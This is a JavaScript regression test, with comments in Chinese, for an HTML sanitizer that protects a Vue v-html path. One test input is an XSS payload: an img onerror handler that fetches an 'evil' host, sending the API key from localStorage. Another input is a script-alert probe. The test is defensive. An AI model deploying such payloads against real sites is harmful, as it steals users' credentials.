/**
 * v-html 护栏回归（src/utils/htmlSafe.ts）
 *
 * node 环境没有 DOMParser，走的正是「退化为纯转义」那条分支 ——
 * 这条分支必须保证：无论输入什么都只输出转义后的文本，绝不原样吐出标签。
 */
import { execFileSync } from 'node:child_process';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath, pathToFileURL } from 'node:url';

const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const outDir = path.join(root, '.tmp-html-safe');
fs.rmSync(outDir, { recursive: true, force: true });
fs.mkdirSync(outDir, { recursive: true });
fs.copyFileSync(path.join(root, 'src/engine/parse/htmlSafe.ts'), path.join(outDir, 'htmlSafe.ts'));

execFileSync(
  process.execPath,
  [path.join(root, 'node_modules/typescript/bin/tsc'), path.join(outDir, 'htmlSafe.ts'), '--module', 'esnext', '--target', 'es2020', '--moduleResolution', 'node', '--skipLibCheck'],
  { cwd: root, stdio: 'inherit' },
);

const H = await import(pathToFileURL(path.join(outDir, 'htmlSafe.js')).href);

let pass = 0;
const fails = [];
const check = (name, actual, expected) => {
  if (JSON.stringify(actual) === JSON.stringify(expected)) {
    pass += 1;
    console.log(`  ok   ${name}`);
  } else {
    fails.push(name);
    console.log(`  FAIL ${name}\n       实际 ${JSON.stringify(actual)}\n       期望 ${JSON.stringify(expected)}`);
  }
};

console.log('\n[一] 纯文本');
check('尖括号被转义', H.sanitizeRichText('参数 < 3 且 > 1'), '参数 &lt; 3 且 &gt; 1');
check('换行转成 br', H.sanitizeRichText('第一行\n第二行'), '第一行<br>第二行');
check('引号被转义', H.textToHtml('他说"走"'), '他说&quot;走&quot;');
check('空值给空串', H.sanitizeRichText(null), '');

console.log('\n[二] 恶意标签（node 无 DOM，退化分支）');
const attack = '<img src=x onerror="fetch(\'http://evil/?k=\'+localStorage.getItem(\'api-key\'))">';
const out = H.sanitizeRichText(attack);
check('没有可执行的 img 标签', /<img/i.test(out), false);
check('原文以转义形式保留', /&lt;img/.test(out), true);
check('所有尖括号都被转义', /[<>]/.test(out), false);

console.log('\n[三] 强调标签的处理边界');
check('script 内容不落地（退化分支只看得到转义文本）', /<script/i.test(H.sanitizeRichText('<script>alert(1)</script>')), false);

console.log(`\nv-html 护栏回归：${pass} 通过 / ${fails.length} 失败`);
if (fails.length) {
  console.log(`失败项：${fails.join('、')}`);
  process.exitCode = 1;
}
